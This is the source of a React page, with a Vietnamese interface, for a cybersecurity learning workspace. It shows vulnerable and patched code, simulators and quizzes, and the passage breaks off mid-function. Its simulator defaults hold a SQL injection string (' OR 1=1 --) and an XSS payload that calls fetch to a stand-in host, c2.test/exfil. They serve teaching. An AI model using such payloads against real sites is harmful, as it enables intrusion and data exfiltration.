import { useState, useEffect, useMemo, useRef } from "react"
import { Link, useSearchParams } from "react-router-dom"
import {
  AlertTriangle,
  ArrowLeft,
  BookOpen,
  Check,
  CheckCircle2,
  ChevronLeft,
  ChevronRight,
  Clock,
  Code2,
  Compass,
  Copy,
  FileText,
  FlaskConical,
  Layers,
  List,
  Loader2,
  Lock,
  RotateCcw,
  Shield,
  ShieldAlert,
  ShieldCheck,
  Terminal,
} from "lucide-react"
import {
  AcademicCitationBlock,
  AstParserVisualizer,
  MemoryLayoutSimulator,
  TlsHandshakeVisualizer,
} from "../../components/academic"
import useAuth from "../../hooks/useAuth"
import useLearningStore from "../../stores/useLearningStore"
import useNotificationStore from "../../stores/useNotificationStore"
import { LessonWorkspaceNav } from "./components/LessonWorkspaceNav"
import { LessonQuizPanel } from "./components/LessonQuizPanel"

const EMPTY_COURSES = []
const VALID_TABS = new Set(["theory", "diagram", "code", "quiz"])

const WORKSPACE_TABS = [
  { id: "theory", label: "Lý thuyết", icon: BookOpen },
  { id: "diagram", label: "Mô phỏng", icon: FlaskConical },
  { id: "code", label: "Mã nguồn & Bản vá", icon: Code2 },
  { id: "quiz", label: "Kiểm tra Quiz", icon: FileText },
]

const SECURE_CODE_MAPPING = {
  s1: `// Cấu hình CORS chuẩn Whitelist & Vary Origin:
const ALLOWED_ORIGINS = new Set([
  'https://bank.com',
  'https://app.bank.com'
]);

app.use((req, res, next) => {
  const origin = req.headers.origin;
  if (ALLOWED_ORIGINS.has(origin)) {
    res.header('Access-Control-Allow-Origin', origin);
    res.header('Access-Control-Allow-Credentials', 'true');
    res.header('Vary', 'Origin');
  }
  next();
});`,
  s2: `-- Bản vá SQL an toàn: Tham số hóa truy vấn (Prepared Statements)
PREPARE stmt FROM
  'SELECT id, email, role FROM system_users
   WHERE department = ? AND created_by = ? AND status = ?';
EXECUTE stmt USING @dept, @username, @status;
DEALLOCATE PREPARE stmt;`,
  s3: `// Bản vá XSS phía trình duyệt với textContent & DOMPurify:
import DOMPurify from 'dompurify';

const params = new URLSearchParams(window.location.search);
const redirectTarget = params.get('next');

const statusEl = document.getElementById('status-container');
statusEl.textContent = redirectTarget || 'Sẵn sàng';
// Nếu bắt buộc hiển thị HTML, khử trùng bằng DOMPurify:
// statusEl.innerHTML = DOMPurify.sanitize(redirectTarget);`,
}

const ATTACK_CHAIN_STAGES = [
  {
    step: "01",
    phase: "TRINH SÁT",
    title: "Thu thập & Nhận diện bề mặt tấn công",
    desc: "Phân tích phản hồi giao thức, tiêu đề HTTP/TCP, phiên bản dịch vụ và xác định ranh giới tin cậy.",
    telemetry: "HTTP/1.1 200 OK | Server: nginx/1.22 | Access-Control-Allow-Origin: *",
  },
  {
    step: "02",
    phase: "VƯỢT BỘ LỌC",
    title: "Kiểm chứng bộ lọc & Biến đổi ngữ nghĩa",
    desc: "Đánh giá các quy tắc lọc đầu vào (WAF/Regex) và kiểm tra điểm yếu khi phân tách cú pháp giữa dữ liệu và mã lệnh.",
    telemetry: "WAF Inspection: Bypassed via Lexical Delimiter Escape / Token Split",
  },
  {
    step: "03",
    phase: "ĐIỂM THỰC THI",
    title: "Kích hoạt tại điểm thực thi nhạy cảm",
    desc: "Payload chạm tới điểm xử lý nhạy cảm (Database AST, DOM innerHTML, Stack Buffer, hoặc Metadata Service).",
    telemetry: "Execution Sink: [ALERT] Unvalidated user token altered control flow",
  },
  {
    step: "04",
    phase: "VÁ LỖI & GIÁM SÁT",
    title: "Vá lỗi kiến trúc & Giám sát an ninh",
    desc: "Áp dụng PreparedStatement, cô lập ngữ cảnh, kiểm tra biên bộ nhớ và viết luật phát hiện trên hệ thống giám sát.",
    telemetry: "Patch Status: Parameterized / Bounds-Checked Defense Enforced",
  },
]

function isNumericId(val) {
  if (typeof val === "number") return Number.isFinite(val) && val > 0
  if (typeof val === "string") return /^\d+$/.test(val.trim())
  return false
}

function resolveVisualizerForLesson(course, lesson) {
  const hay = `${course?.id || ""} ${course?.category || ""} ${lesson?.id || ""} ${lesson?.title || ""} ${lesson?.cve || ""} ${lesson?.rfc || ""}`.toLowerCase()

  if (
    course?.category === "reverse" ||
    /stack|buffer|overflow|shellcode|rop|aslr|ghidra|x86_64|cwe-121|cwe-787|nhị phân|ngăn xếp|bộ nhớ/.test(hay)
  ) {
    let initialInputSize = 24
    if (/rop|rip|aslr|tràn bộ đệm|cwe-121/.test(hay)) {
      initialInputSize = 40
    } else if (/kiến trúc|abi|thanh ghi|ghidra/.test(hay)) {
      initialInputSize = 16
    }
    return { type: "memory", initialPayload: "' OR 1=1 --", initialInputSize, initialStep: 0 }
  }

  if (
    course?.category === "network" ||
    course?.id === "mod-sec101" ||
    course?.id === "mod-crypto101" ||
    /tls|ssl|pki|handshake|bắt tay|mật mã|aes|rsa|ecc|hmac|arp|dns|pcap|wireshark|mitm|x\.509/.test(hay)
  ) {
    let initialStep = 0
    if (/hkdf|khóa|diffie|ecdh|rsa|ecc/.test(hay)) {
      initialStep = 2
    } else if (/aes|gcm|aead|hmac|truyền tải/.test(hay)) {
      initialStep = 3
    } else if (/x\.509|pki|ca|serverhello/.test(hay)) {
      initialStep = 1
    }
    return { type: "tls", initialPayload: "' OR 1=1 --", initialInputSize: 16, initialStep }
  }

  if (/xss|dom|innerhtml|cwe-79/.test(hay)) {
    return {
      type: "ast",
      initialPayload: "<img src=x onerror=\"fetch('https://c2.test/exfil')\">",
      initialInputSize: 16,
      initialStep: 0,
    }
  }

  return {
    type: "ast",
    initialPayload: "' OR 1=1 --",
    initialInputSize: 16,
    initialStep: 0,
  }
}

function WorkspaceSkeleton() {
  return (
    <div
      aria-busy="true"
      aria-label="Đang tải không gian học tập"
      className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 py-6 sm:py-8 animate-pulse"
    >
      <div className="flex flex-col lg:flex-row gap-6 items-start">
        <div className="hidden lg:block w-72 xl:w-80 shrink-0 rounded-xl border border-t-border bg-t-surface p-4 space-y-4 h-[520px]">
          <div className="h-5 w-24 rounded bg-t-surface-2" />
          <div className="h-10 w-full rounded bg-t-surface-2" />
          <div className="h-2 w-full rounded bg-t-surface-2" />
          <div className="space-y-2 pt-2">
            {[1, 2, 3, 4, 5].map((i) => (
              <div key={i} className="h-16 rounded-xl bg-t-surface-2" />
            ))}
          </div>
        </div>

        <div className="flex-1 w-full min-w-0 space-y-5">
          <div className="rounded-xl border border-t-border bg-t-surface p-5 space-y-3">
            <div className="h-4 w-40 rounded bg-t-surface-2" />
            <div className="h-7 w-3/4 rounded bg-t-surface-2" />
            <div className="flex gap-2">
              <div className="h-5 w-24 rounded bg-t-surface-2" />
              <div className="h-5 w-32 rounded bg-t-surface-2" />
            </div>
          </div>
          <div className="h-11 w-full rounded-xl bg-t-surface border border-t-border" />
          <div className="h-96 w-full rounded-xl bg-t-surface border border-t-border" />
        </div>
      </div>
    </div>
  )
}

function WorkspaceMainContent({
  course,
  lesson,
  lessonIndex,
  totalLessons,
  activeTab,
  onTabChange,
  isDone,
  isLocked,
  togglingLessonId,
  onToggleLesson,
  onNextLesson,
  onPrevLesson,
  onUnlockRedirect,
  onLaunchLab,
  onOpenMobileNav,
  mobileTriggerRef,
}) {
  const defaultSim = useMemo(
    () => resolveVisualizerForLesson(course, lesson),
    [course, lesson]
  )
  const [selectedChainStep, setSelectedChainStep] = useState(0)
  const [simType, setSimType] = useState(defaultSim.type)
  const [copiedPayload, setCopiedPayload] = useState(false)
  const tabRefs = useRef({})

  const isTogglingCurrent = togglingLessonId === lesson.id

  const securePatchCode =
    lesson.secureSnippet ||
    SECURE_CODE_MAPPING[lesson.id] ||
    `// Triển khai phòng thủ chuẩn an toàn:
// 1. Kiểm tra kiểu dữ liệu & schema nghiêm ngặt ở phía máy chủ
// 2. Áp dụng nguyên lý đặc quyền tối thiểu
// 3. Ràng buộc phiên xác thực & ghi nhật ký giám sát
const secureResult = await enforceSecurityGuardrail(userInput, {
  sanitize: true,
  requireAuth: true,
  logContext: { lesson: "${lesson.id}", mitre: "${lesson.mitre || ""}" }
});`

  const handleCopyPayload = () => {
    if (!lesson.payloadExample) return
    navigator.clipboard.writeText(lesson.payloadExample)
    setCopiedPayload(true)
    useNotificationStore
      .getState()
      .info("Đã sao chép mẫu kiểm thử", "Đã lưu mẫu payload kiểm thử vào bộ nhớ tạm.")
    setTimeout(() => setCopiedPayload(false), 2000)
  }

  const handleTabKeyDown = (e, idx) => {
    let targetIdx = null
    if (e.key === "ArrowRight") targetIdx = (idx + 1) % WORKSPACE_TABS.length
    else if (e.key === "ArrowLeft")
      targetIdx = (idx - 1 + WORKSPACE_TABS.length) % WORKSPACE_TABS.length
    else if (e.key === "Home") targetIdx = 0
    else if (e.key === "End") targetIdx = WORKSPACE_TABS.length - 1

    if (targetIdx !== null) {
      e.preventDefault()
      const nextTab = WORKSPACE_TABS[targetIdx]
      onTabChange(nextTab.id)
      tabRefs.current[nextTab.id]?.focus()
    }
  }

  return (
    <div className="flex-1 w-full min-w-0 space-y-5">
      {/* Compact Focused Workspace Header */}
      <header className="rounded-xl bg-t-surface border border-t-border p-4 sm:p-5 space-y-3.5 shadow-xs">
        <div className="flex flex-wrap items-center justify-between gap-2.5">
          <div className="flex items-center gap-2 flex-wrap min-w-0">
            <button
              ref={mobileTriggerRef}
              type="button"
              onClick={onOpenMobileNav}
              aria-label="Mở danh sách bài học"
              className="lg:hidden inline-flex items-center gap-1.5 px-2.5 py-1.5 rounded-lg bg-t-surface-2 hover:bg-t-hover text-t-text border border-t-border text-xs font-medium cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent"
            >
              <List className="w-3.5 h-3.5 text-t-accent shrink-0" />
              <span>Bài học ({lessonIndex + 1}/{totalLessons})</span>
            </button>

            <Link
              to="/learning"
              className="hidden lg:inline-flex items-center gap-1 text-xs font-mono-tech text-t-text-3 hover:text-t-accent transition-colors focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent rounded"
            >
              <ArrowLeft className="w-3.5 h-3.5 shrink-0" />
              <span>Danh mục học phần</span>
            </Link>

            <span className="text-t-border hidden lg:inline" aria-hidden="true">
              /
            </span>

            <span className="px-2 py-0.5 rounded text-[11px] font-mono-tech font-semibold bg-t-accent-bg text-t-accent border border-t-accent/25 shrink-0">
              {course.code} · BÀI {String(lessonIndex + 1).padStart(2, "0")}/{String(totalLessons).padStart(2, "0")}
            </span>

            {isDone && (
              <span className="px-2 py-0.5 rounded text-[11px] font-mono-tech font-semibold bg-t-ok-bg text-t-ok border border-t-ok/25 inline-flex items-center gap-1 shrink-0">
                <CheckCircle2 className="w-3 h-3" />
                <span>Đã hoàn thành</span>
              </span>
            )}
          </div>

          <div className="flex items-center gap-2 flex-wrap">
            <button
              type="button"
              onClick={onLaunchLab}
              className="px-3 py-1.5 rounded-lg bg-t-surface-2 hover:bg-t-hover text-t-text font-mono-tech text-xs font-medium inline-flex items-center gap-1.5 transition-colors cursor-pointer border border-t-border whitespace-nowrap focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent"
            >
              <Terminal className="w-3.5 h-3.5 text-t-accent shrink-0" />
              <span>Mở Sandbox</span>
            </button>

            <button
              type="button"
              disabled={isTogglingCurrent || isLocked}
              onClick={() => onToggleLesson(lesson.id)}
              className={`px-3 py-1.5 rounded-lg font-mono-tech text-xs font-semibold transition-colors inline-flex items-center gap-1.5 cursor-pointer disabled:opacity-50 border whitespace-nowrap focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent ${
                isDone
                  ? "bg-t-ok-bg border-t-ok/30 text-t-ok"
                  : "bg-t-accent hover:bg-t-accent-hover border-t-accent text-white"
              }`}
            >
              {isTogglingCurrent ? (
                <>
                  <Loader2 className="w-3.5 h-3.5 animate-spin shrink-0" />
                  <span>Đang lưu...</span>
                </>
              ) : (
                <>
                  <CheckCircle2 className="w-3.5 h-3.5 shrink-0" />
                  <span>{isDone ? "Đã hoàn thành" : "Đánh dấu hoàn thành"}</span>
                </>
              )}
            </button>
          </div>
        </div>

        <div className="space-y-2">
          <div className="flex flex-col sm:flex-row sm:items-start justify-between gap-2">
            <h1 className="font-serif-editorial text-xl sm:text-2xl font-medium text-t-text tracking-tight leading-snug break-words min-w-0">
              {lesson.title}
            </h1>
            <div className="flex items-center gap-1.5 text-xs font-mono-tech text-t-text-3 shrink-0 pt-0.5">
              <Clock className="w-3.5 h-3.5 text-t-accent shrink-0" />
              <span>{lesson.duration || "30 phút"}</span>
            </div>
          </div>

          <div className="flex flex-wrap gap-2 text-[11px] font-mono-tech">
            {lesson.objective && (
              <span className="px-2.5 py-0.5 rounded bg-t-surface-2 text-t-text border border-t-border break-words">
                Mục tiêu: {lesson.objective}
              </span>
            )}
            {lesson.mitre && (
              <span className="px-2.5 py-0.5 rounded bg-t-warn-bg text-t-warn border border-t-warn/25">
                MITRE: {lesson.mitre}
              </span>
            )}
            {lesson.cve && (
              <span className="px-2.5 py-0.5 rounded bg-t-accent-bg text-t-accent border border-t-accent/25">
                {lesson.cve}
              </span>
            )}
          </div>
        </div>
      </header>

      {/* Prerequisite Lock Notice if URL points directly to a locked lesson */}
      {isLocked ? (
        <div className="p-6 sm:p-8 rounded-xl bg-t-surface border border-t-border text-center space-y-4">
          <div className="w-11 h-11 rounded-full bg-t-surface-2 border border-t-border flex items-center justify-center mx-auto text-t-warn">
            <Lock className="w-5 h-5" />
          </div>
          <div className="space-y-1.5 max-w-md mx-auto">
            <h2 className="text-base font-semibold text-t-text">
              Bài học đang bị khóa theo thứ tự tiên quyết
            </h2>
            <p className="text-xs text-t-text-3 leading-relaxed">
              Bạn cần hoàn thành bài học trước đó trong học phần để mở khóa nội dung{" "}
              <strong className="text-t-text">{lesson.title}</strong>.
            </p>
          </div>
          <div className="flex items-center justify-center gap-2.5 flex-wrap">
            <button
              type="button"
              onClick={onUnlockRedirect}
              className="px-4 py-2 rounded-lg bg-t-accent hover:bg-t-accent-hover text-white text-xs font-semibold cursor-pointer"
            >
              Chuyển đến bài học khả dụng gần nhất
            </button>
            <Link
              to="/learning"
              className="px-4 py-2 rounded-lg bg-t-surface-2 hover:bg-t-hover text-t-text text-xs font-medium border border-t-border"
            >
              Quay lại Danh mục
            </Link>
          </div>
        </div>
      ) : (
        <>
          {/* 4-Tab Bar (Keyboard accessible + wraps cleanly on 390px) */}
          <div
            role="tablist"
            aria-label="Khu vực nội dung bài học"
            className="flex flex-wrap items-center gap-1.5 p-1.5 rounded-xl bg-t-surface border border-t-border"
          >
            {WORKSPACE_TABS.map((tab, idx) => {
              const Icon = tab.icon
              const isActive = activeTab === tab.id
              return (
                <button
                  key={tab.id}
                  ref={(el) => {
                    tabRefs.current[tab.id] = el
                  }}
                  id={`workspace-tab-${tab.id}`}
                  type="button"
                  role="tab"
                  tabIndex={isActive ? 0 : -1}
                  aria-selected={isActive}
                  aria-controls={`workspace-panel-${tab.id}`}
                  onClick={() => onTabChange(tab.id)}
                  onKeyDown={(e) => handleTabKeyDown(e, idx)}
                  className={`flex-1 sm:flex-none px-3.5 py-2 rounded-lg text-xs font-semibold transition-colors inline-flex items-center justify-center gap-2 cursor-pointer whitespace-nowrap focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent ${
                    isActive
                      ? "bg-t-accent text-white shadow-xs"
                      : "text-t-text-3 hover:text-t-text hover:bg-t-hover"
                  }`}
                >
                  <Icon className="w-3.5 h-3.5 shrink-0" />
                  <span>{tab.label}</span>
                </button>
              )
            })}
          </div>

          {/* Tab Panels */}
          <div
            id={`workspace-panel-${activeTab}`}
            role="tabpanel"
            aria-labelledby={`workspace-tab-${activeTab}`}
            className="space-y-5"
          >
            {/* TAB 1: THEORY */}
            {activeTab === "theory" && (
              <div className="space-y-5">
                <AcademicCitationBlock
                  mitre={lesson.mitre || course.mitre || ""}
                  cve={lesson.cve || ""}
                  rfc={lesson.rfc || course.rfc || ""}
                  bloomLevel={lesson.bloomLevel || course.bloomLevel || "Phân tích & Đánh giá"}
                  references={lesson.references || course.references || []}
                />

                <section className="p-5 rounded-xl bg-t-surface border border-t-border space-y-2.5">
                  <div className="flex items-center gap-2 text-t-accent font-mono-tech font-semibold text-xs uppercase tracking-wider">
                    <Shield className="w-4 h-4 shrink-0" />
                    <span>Chuyên khảo lý thuyết trọng tâm</span>
                  </div>
                  <p className="text-sm sm:text-[15px] text-t-text leading-[1.75] font-sans whitespace-pre-line">
                    {lesson.theory}
                  </p>
                </section>

                {/* 4-Stage Attack Chain Inspector */}
                <section className="space-y-3">
                  <div className="flex items-center justify-between gap-2 flex-wrap">
                    <h2 className="text-xs font-mono-tech font-semibold text-t-text-3 uppercase tracking-wider flex items-center gap-2">
                      <Compass className="w-4 h-4 text-t-accent shrink-0" />
                      <span>Chuỗi kích hoạt &amp; Phòng thủ đa tầng</span>
                    </h2>
                    <button
                      type="button"
                      onClick={() => onTabChange("diagram")}
                      className="text-xs font-mono-tech font-semibold text-t-accent hover:underline cursor-pointer inline-flex items-center gap-1"
                    >
                      <FlaskConical className="w-3.5 h-3.5" />
                      <span>Mở mô phỏng cơ chế →</span>
                    </button>
                  </div>

                  <div className="grid grid-cols-1 sm:grid-cols-2 xl:grid-cols-4 gap-3">
                    {ATTACK_CHAIN_STAGES.map((st, idx) => {
                      const isSelected = selectedChainStep === idx
                      return (
                        <button
                          key={st.step}
                          type="button"
                          onClick={() => setSelectedChainStep(idx)}
                          className={`text-left p-3.5 rounded-xl border transition-colors cursor-pointer space-y-1.5 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent ${
                            isSelected
                              ? "bg-t-surface border-t-accent ring-1 ring-t-accent/25"
                              : "bg-t-surface-2 hover:bg-t-surface border-t-border"
                          }`}
                        >
                          <div className="flex items-center justify-between gap-1.5">
                            <span
                              className={`text-[10px] font-mono-tech font-bold px-1.5 py-0.5 rounded ${
                                isSelected
                                  ? "bg-t-accent text-white"
                                  : "bg-t-surface text-t-text-3 border border-t-border"
                              }`}
                            >
                              BƯỚC {st.step}
                            </span>
                            <span className="text-[10px] font-mono-tech font-semibold text-t-accent truncate">
                              {st.phase}
                            </span>
                          </div>
                          <h3 className="text-xs font-semibold text-t-text leading-snug line-clamp-2">
                            {st.title}
                          </h3>
                        </button>
                      )
                    })}
                  </div>

                  <div className="p-4 rounded-xl bg-t-surface border border-t-border space-y-2.5">
                    <div className="flex items-center justify-between text-xs font-mono-tech flex-wrap gap-2">
                      <span className="font-semibold text-t-accent flex items-center gap-2">
                        <Terminal className="w-3.5 h-3.5 shrink-0" />
                        <span>
                          BƯỚC {ATTACK_CHAIN_STAGES[selectedChainStep].step}:{" "}
                          {ATTACK_CHAIN_STAGES[selectedChainStep].title}
                        </span>
                      </span>
                      <span className="text-[10px] text-t-text-3">
                        NHẬT KÝ GIÁM SÁT (LOG)
                      </span>
                    </div>
                    <p className="text-xs text-t-text-3 leading-relaxed font-sans">
                      {ATTACK_CHAIN_STAGES[selectedChainStep].desc}
                    </p>
                    <div className="p-3 rounded-lg bg-t-terminal-bg border border-t-border font-mono-tech text-[11px] text-t-ok overflow-x-auto">
                      <code>{ATTACK_CHAIN_STAGES[selectedChainStep].telemetry}</code>
                    </div>
                  </div>
                </section>

                {/* Sandbox Trigger Card */}
                <div className="p-4 rounded-xl bg-t-surface-2 border border-t-border flex flex-col sm:flex-row items-start sm:items-center justify-between gap-4">
                  <div className="space-y-1">
                    <div className="flex items-center gap-2 text-t-text font-mono-tech text-xs font-semibold">
                      <Terminal className="w-4 h-4 text-t-accent shrink-0" />
                      <span>Môi trường thực hành cô lập (Sandbox Terminal)</span>
                    </div>
                    <p className="text-xs text-t-text-3">
                      Khởi động phiên dòng lệnh Linux cô lập để kiểm chứng cơ chế tấn công và trích xuất bằng chứng.
                    </p>
                  </div>

                  <button
                    type="button"
                    onClick={onLaunchLab}
                    className="px-4 py-2 rounded-lg bg-t-accent hover:bg-t-accent-hover text-white font-semibold text-xs inline-flex items-center gap-2 shrink-0 transition-colors cursor-pointer whitespace-nowrap focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent"
                  >
                    <Terminal className="w-3.5 h-3.5" />
                    <span>Mở Sandbox thực hành</span>
                  </button>
                </div>
              </div>
            )}

            {/* TAB 2: DIAGRAM / SIMULATOR */}
            {activeTab === "diagram" && (
              <div className="space-y-5">
                <div className="p-4 rounded-xl bg-t-surface border border-t-border flex flex-col md:flex-row md:items-center justify-between gap-3">
                  <div className="space-y-1 min-w-0">
                    <div className="flex items-center gap-2 font-mono-tech text-xs font-semibold text-t-accent">
                      <FlaskConical className="w-4 h-4 shrink-0" />
                      <span>Phòng thí nghiệm trực quan cơ chế hệ thống</span>
                    </div>
                    <p className="text-xs text-t-text-3 font-sans break-words">
                      Hệ thống tự chọn mô hình phù hợp nhất với bài{" "}
                      <strong className="text-t-text">{lesson.title}</strong>. Bạn có thể chuyển đổi giữa 3 bộ mô phỏng bên cạnh.
                    </p>
                  </div>

                  <div
                    role="group"
                    aria-label="Chọn mô hình mô phỏng"
                    className="flex items-center gap-1.5 flex-wrap shrink-0"
                  >
                    {[
                      { id: "ast", label: "Phân tích AST", icon: Code2 },
                      { id: "memory", label: "Bộ nhớ Stack", icon: Layers },
                      { id: "tls", label: "Bắt tay TLS 1.3", icon: Lock },
                    ].map((item) => {
                      const Icon = item.icon
                      const isActive = simType === item.id
                      const isRecommended = defaultSim.type === item.id
                      return (
                        <button
                          key={item.id}
                          type="button"
                          onClick={() => setSimType(item.id)}
                          className={`px-3 py-1.5 rounded-lg text-xs font-mono-tech font-medium inline-flex items-center gap-1.5 transition-colors cursor-pointer whitespace-nowrap border focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent ${
                            isActive
                              ? "bg-t-accent text-white border-t-accent"
                              : "bg-t-surface-2 text-t-text-3 border-t-border hover:text-t-text"
                          }`}
                        >
                          <Icon className="w-3.5 h-3.5 shrink-0" />
                          <span>{item.label}</span>
                          {isRecommended && (
                            <span
                              className={`text-[10px] px-1.5 py-0.5 rounded ${
                                isActive
                                  ? "bg-white/20 text-white"
                                  : "bg-t-accent-bg text-t-accent"
                              }`}
                            >
                              Khớp bài
                            </span>
                          )}
                        </button>
                      )
                    })}
                  </div>
                </div>

                {simType === "ast" && (
                  <AstParserVisualizer initialPayload={defaultSim.initialPayload} />
                )}
                {simType === "memory" && (
                  <MemoryLayoutSimulator initialInputSize={defaultSim.initialInputSize} />
                )}
                {simType === "tls" && (
                  <TlsHandshakeVisualizer initialStep={defaultSim.initialStep} />
                )}
              </div>
            )}

            {/* TAB 3: CODE & PATCH */}
            {activeTab === "code" && (
              <div className="space-y-5">
                <div className="flex items-center justify-between flex-wrap gap-2">
                  <div className="flex items-center gap-2">
                    <Code2 className="w-4 h-4 text-t-accent shrink-0" />
                    <h2 className="text-xs font-mono-tech font-semibold text-t-text-3 uppercase tracking-wider">
                      Đối chiếu mã nguồn: Đoạn mã lỗi và Bản vá phòng thủ
                    </h2>
                  </div>
                  <span className="text-[11px] font-mono-tech text-t-accent">
                    Chuẩn hóa OWASP ASVS &amp; NIST
                  </span>
                </div>

                {!lesson.codeSnippet ? (
                  <div className="p-8 text-center bg-t-surface rounded-xl border border-t-border space-y-3">
                    <Code2 className="w-8 h-8 text-t-text-3 mx-auto" />
                    <p className="text-xs text-t-text-3">
                      Bài học này tập trung vào phân tích kiến trúc và chưa có đoạn mã nguồn đối chiếu trực tiếp.
                    </p>
                    <button
                      type="button"
                      onClick={() => onTabChange("quiz")}
                      className="px-4 py-2 rounded-lg bg-t-accent hover:bg-t-accent-hover text-white text-xs font-semibold cursor-pointer"
                    >
                      Chuyển sang Kiểm tra Quiz
                    </button>
                  </div>
                ) : (
                  <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
                    {/* Vulnerable Code */}
                    <div className="rounded-xl border border-t-crit/30 bg-t-surface overflow-hidden flex flex-col">
                      <div className="px-3.5 py-2.5 bg-t-crit-bg border-b border-t-crit/25 flex items-center justify-between text-xs font-mono-tech gap-2">
                        <span className="font-semibold text-t-crit flex items-center gap-1.5">
                          <ShieldAlert className="w-3.5 h-3.5 shrink-0" />
                          <span>MÃ NGUỒN LỖI (CHƯA VÁ)</span>
                        </span>
                        <span className="text-[10px] px-1.5 py-0.5 rounded bg-t-crit-bg text-t-crit whitespace-nowrap">
                          RỦI RO CAO
                        </span>
                      </div>

                      <div className="p-4 bg-t-terminal-bg font-mono-tech text-xs text-t-terminal-text overflow-x-auto flex-1 leading-relaxed whitespace-pre">
                        <code>{lesson.codeSnippet}</code>
                      </div>

                      <div className="p-3 bg-t-crit-bg border-t border-t-crit/25 text-[11px] font-sans text-t-crit">
                        <strong>Điểm yếu:</strong> Dữ liệu không tin cậy vượt qua ranh giới kiểm soát và tác động trực tiếp đến luồng thực thi.
                      </div>
                    </div>

                    {/* Hardened Defense Patch */}
                    <div className="rounded-xl border border-t-ok/30 bg-t-surface overflow-hidden flex flex-col">
                      <div className="px-3.5 py-2.5 bg-t-ok-bg border-b border-t-ok/25 flex items-center justify-between text-xs font-mono-tech gap-2">
                        <span className="font-semibold text-t-ok flex items-center gap-1.5">
                          <ShieldCheck className="w-3.5 h-3.5 shrink-0" />
                          <span>BẢN VÁ AN TOÀN (PHÒNG THỦ)</span>
                        </span>
                        <span className="text-[10px] px-1.5 py-0.5 rounded bg-t-ok-bg text-t-ok whitespace-nowrap">
                          ĐÃ GIA CỐ
                        </span>
                      </div>

                      <div className="p-4 bg-t-terminal-bg font-mono-tech text-xs text-t-terminal-text overflow-x-auto flex-1 leading-relaxed whitespace-pre">
                        <code>{securePatchCode}</code>
                      </div>

                      <div className="p-3 bg-t-ok-bg border-t border-t-ok/25 text-[11px] font-sans text-t-ok">
                        <strong>Khắc phục:</strong> Tách biệt dữ liệu và cấu trúc lệnh, áp dụng danh sách cho phép hoặc tham số hóa và ghi nhật ký giám sát.
                      </div>
                    </div>
                  </div>
                )}

                {lesson.payloadExample && (
                  <div className="p-4 rounded-xl bg-t-surface border border-t-border space-y-2.5">
                    <div className="flex items-center justify-between gap-2 flex-wrap">
                      <span className="text-xs font-mono-tech font-semibold text-t-text uppercase tracking-wider flex items-center gap-1.5">
                        <Terminal className="w-3.5 h-3.5 text-t-accent shrink-0" />
                        <span>Mẫu kiểm thử khai thác</span>
                      </span>

                      <button
                        type="button"
                        onClick={handleCopyPayload}
                        className="px-2.5 py-1 rounded-lg bg-t-surface-2 hover:bg-t-hover text-t-text font-mono-tech text-xs inline-flex items-center gap-1.5 transition-colors cursor-pointer border border-t-border focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent"
                      >
                        {copiedPayload ? (
                          <>
                            <Check className="w-3.5 h-3.5 text-t-ok" />
                            <span className="text-t-ok">Đã sao chép</span>
                          </>
                        ) : (
                          <>
                            <Copy className="w-3.5 h-3.5" />
                            <span>Sao chép mẫu</span>
                          </>
                        )}
                      </button>
                    </div>

                    <div className="p-3 rounded-lg bg-t-terminal-bg border border-t-border font-mono-tech text-xs text-t-warn break-all select-all">
                      <code>{lesson.payloadExample}</code>
                    </div>
                  </div>
                )}
              </div>
            )}

            {/* TAB 4: QUIZ */}
            {activeTab === "quiz" && (
              <LessonQuizPanel
                key={`${course.id}:${lesson.id}`}
                course={course}
                lesson={lesson}
                onSwitchTab={onTabChange}
                onLaunchLab={onLaunchLab}
              />
            )}
          </div>
        </>
      )}

      {/* Workspace Footer Lesson Controls */}
      <footer className="p-4 rounded-xl bg-t-surface border border-t-border flex flex-col sm:flex-row items-center justify-between gap-3">
        <div className="flex items-center gap-2 w-full sm:w-auto">
          <button
            type="button"
            onClick={onPrevLesson}
            disabled={lessonIndex === 0}
            className="flex-1 sm:flex-none px-3.5 py-2 rounded-lg bg-t-surface-2 hover:bg-t-hover disabled:opacity-40 text-t-text font-mono-tech text-xs inline-flex items-center justify-center gap-1.5 transition-colors cursor-pointer disabled:cursor-not-allowed border border-t-border focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent"
          >
            <ChevronLeft className="w-4 h-4 shrink-0" />
            <span>Bài trước</span>
          </button>

          <span className="text-xs font-mono-tech text-t-text-3 hidden sm:inline px-2">
            {lessonIndex + 1} / {totalLessons}
          </span>

          <button
            type="button"
            onClick={onNextLesson}
            disabled={isTogglingCurrent}
            className="flex-1 sm:flex-none px-4 py-2 rounded-lg bg-t-accent hover:bg-t-accent-hover disabled:opacity-50 text-white font-semibold text-xs inline-flex items-center justify-center gap-1.5 transition-colors cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent"
          >
            <span>
              {lessonIndex < totalLessons - 1 ? "Bài tiếp theo" : "Hoàn tất học phần"}
            </span>
            <ChevronRight className="w-4 h-4 shrink-0" />
          </button>
        </div>

        <Link
          to="/learning"
          className="w-full sm:w-auto text-center px-4 py-2 rounded-lg bg-t-surface-2 hover:bg-t-hover text-t-text-3 hover:text-t-text text-xs font-semibold transition-colors border border-t-border"
        >
          Về danh mục học phần
        </Link>
      </footer>
    </div>
  )
}

export default function LearningWorkspace() {
  const [searchParams, setSearchParams] = useSearchParams()
  const { user, isAuthenticated, isInitializing } = useAuth()

  const audience = isAuthenticated
    ? JSON.stringify([user?.id, user?.role, user?.roles])
    : "guest"

  const catalogReady =
    useLearningStore((s) => s.catalogAudience === audience) && !isInitializing
  const storedCourses = useLearningStore((s) => s.courses)
  const courses = catalogReady ? storedCourses : EMPTY_COURSES
  const completedLessons = useLearningStore((s) => s.completedLessons)
  const quizResults = useLearningStore((s) => s.quizResults)
  const loadingCourseIds = useLearningStore((s) => s.loadingCourseIds)
  const syncStatus = useLearningStore((s) => s.syncStatus)
  const syncError = useLearningStore((s) => s.syncError)

  const {
